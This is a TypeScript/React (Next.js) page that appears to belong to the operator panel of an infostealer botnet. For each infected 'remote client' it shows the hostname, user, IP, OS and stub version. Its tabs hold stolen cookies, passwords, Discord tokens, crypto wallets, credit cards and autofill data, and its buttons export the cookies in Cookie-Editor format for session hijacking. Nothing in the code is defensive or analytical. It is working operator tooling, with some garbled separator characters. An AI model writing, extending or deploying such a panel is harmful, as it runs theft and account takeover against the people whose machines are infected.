import Link from "next/link";
import { notFound } from "next/navigation";
import { ArrowUpRight, Clock, Cookie, Download, HardDrive, Monitor, Trash2, Wifi, WifiOff } from "lucide-react";
import { requireUser } from "@/lib/auth-helpers";
import { db } from "@/lib/db";
import { operatorId } from "@/lib/operator";
import { isMasked, canManage } from "@/lib/visibility";
import { Badge } from "@/components/ui/badge";
import { Button } from "@/components/ui/button";
import { Card } from "@/components/ui/card";
import { EmptyState } from "@/components/ui/empty-state";
import { LogsTable, type LogRow } from "@/components/logs/logs-table";
import { ClientActions } from "@/components/logs/client-actions";
import { cn, formatDate, timeAgo } from "@/lib/utils";

export const dynamic = "force-dynamic";

const TABS = ["cookies", "passwords", "discord", "wallets", "creditcards", "autofills", "hits"] as const;

export default async function ClientPage({
  params,
  searchParams,
}: {
  params: Promise<{ id: string }>;
  searchParams: Promise<{ tab?: string }>;
}) {
  const user = await requireUser();
  const masked = isMasked(user);
  const ownerId = await operatorId();
  const { id } = await params;
  const { tab: rawTab } = await searchParams;

  const session = await db.session.findFirst({ where: { id, ownerId } });
  if (!session) notFound();

  const tab = masked ? "cookies" : (TABS as readonly string[]).includes(rawTab ?? "") ? rawTab! : "cookies";
  const online = session.online && session.lastSeen.getTime() > Date.now() - 120_000;

  const [grouped, rows, totals] = await Promise.all([
    db.logEntry.groupBy({ by: ["category"], where: { sessionId: id }, _count: { _all: true } }),
    db.logEntry.findMany({
      where: { sessionId: id, category: tab },
      orderBy: { createdAt: "desc" },
      take: masked ? 5 : 100,
      include: {
        session: {
          select: { id: true, hostname: true, user: true, ip: true, os: true, browser: true, version: true, stubId: true },
        },
      },
    }),
    db.logEntry.count({ where: { sessionId: id } }),
  ]);

  const counts = new Map(grouped.map((g) => [g.category, g._count._all]));
  const seen = new Set<string>();
  const unique = rows.filter((row) => {
    const d = row.data as Record<string, unknown>;
    const key = [d.domain, d.name, d.url, d.field, d.number, d.value].join("|").toLowerCase();
    if (seen.has(key)) return false;
    seen.add(key);
    return true;
  });

  const display: LogRow[] = unique.map((r) => ({
    id: r.id,
    category: r.category,
    module: r.module,
    createdAt: r.createdAt.toISOString(),
    data: r.data as Record<string, unknown>,
    session: r.session,
    wallets: 0,
    apps: 0,
  }));

  return (
    <div className="mx-auto max-w-[1300px]">
      <div className="mb-4 flex flex-wrap items-start justify-between gap-3">
        <div className="min-w-0">
          <Link href="/remote" className="text-[10px] uppercase tracking-[0.16em] text-faint hover:text-emerald">
            Remote clients
          </Link>
          <h1 className="mt-1 flex flex-wrap items-center gap-2 text-[28px] font-bold tracking-[-0.03em] sm:text-[36px]">
            {session.hostname}
            <span
              className={cn(
                "flex items-center gap-1 rounded-full border px-2 py-0.5 text-[9.5px] font-semibold",
                online ? "border-emerald/25 bg-emerald/10 text-emerald" : "border-border bg-card text-faint",
              )}
            >
              {online ? <Wifi className="size-2.5" /> : <WifiOff className="size-2.5" />}
              {online ? "online" : "offline"}
            </span>
          </h1>
          <p className="mt-1 text-[12px] text-muted">
            {session.user} Ã‚Â· <span className="font-mono">{session.ip}</span>
            {session.geo ? ` Ã‚Â· ${session.geo}` : ""} Ã‚Â· {session.os}
          </p>
        </div>
        <div className="flex flex-wrap items-center gap-2">
          <Button asChild variant="primary" size="sm">
            <a href={`/api/export/all?session=${id}`}>
              <Download className="size-3.5" /> {masked ? "Cookies" : "Download client"}
            </a>
          </Button>
          <Button asChild variant="secondary" size="sm">
            <a href={`/api/cookies/export?session=${id}&format=cookieeditor`}>
              <Cookie className="size-3.5" /> Cookie-Editor
            </a>
          </Button>
          <Button asChild variant="secondary" size="sm">
            <Link href="/remote">
              Monitor <ArrowUpRight className="size-3.5" />
            </Link>
          </Button>
          {!masked ? <ClientActions sessionId={id} hostname={session.hostname} /> : null}
        </div>
      </div>

      <div className="grid gap-3 sm:grid-cols-4">
        {[
          { label: "CAPTURED ROWS", value: totals.toLocaleString("en-US"), Icon: HardDrive },
          { label: "STUB VERSION", value: session.version ?? "Ã¢â‚¬â€", Icon: Monitor },
          { label: "FIRST SEEN", value: formatDate(session.connectedAt).split(",")[0], Icon: Clock },
          { label: "LAST SEEN", value: timeAgo(session.lastSeen), Icon: Clock },
        ].map((stat) => (
          <Card key={stat.label} className="p-4">
            <div className="flex items-center gap-1.5 text-[9px] font-semibold uppercase tracking-[0.12em] text-faint">
              <stat.Icon className="size-3 text-emerald" /> {stat.label}
            </div>
            <div className="mt-2 truncate text-[18px] font-semibold">{stat.value}</div>
          </Card>
        ))}
      </div>

      <div className="mt-4 flex flex-wrap items-center gap-1.5">
        {TABS.filter((t) => !masked || t === "cookies").map((t) => (
          <Link
            key={t}
            href={`/clients/${id}?tab=${t}`}
            className={cn(
              "flex h-8 items-center gap-1.5 rounded-full border px-3 text-[11px] font-medium capitalize",
              tab === t
                ? "border-emerald/35 bg-emerald/10 text-emerald"
                : "border-border bg-card text-muted hover:text-ink",
            )}
          >
            {t === "creditcards" ? "cards" : t}
            <span className={cn("rounded-full px-1.5 text-[9px]", tab === t ? "bg-emerald/15" : "bg-[#18211C] text-faint")}>
              {counts.get(t) ?? 0}
            </span>
          </Link>
        ))}
      </div>

      <div className="mt-3 overflow-hidden rounded-card border border-border bg-card">
        <div className="flex items-center justify-between border-b border-border px-4 py-2 text-[10.5px] text-muted">
          <span className="flex items-center gap-2">
            <span className="size-1.5 rounded-full bg-emerald" /> {display.length} shown
            {masked ? <Badge variant="emerald">newest 5</Badge> : null}
          </span>
          <span className="text-faint">{counts.get(tab) ?? 0} captured</span>
        </div>
        {display.length === 0 ? (
          <EmptyState
            icon={HardDrive}
            title="Nothing captured in this category yet."
            description="The client reports on its next cycle. Run the stub again or pick another category."
          />
        ) : (
          <LogsTable rows={display} canManage={canManage(user)} filter={{ category: tab, q: "" }} sessionId={id} />
        )}
      </div>
    </div>
  );
}

void Trash2;
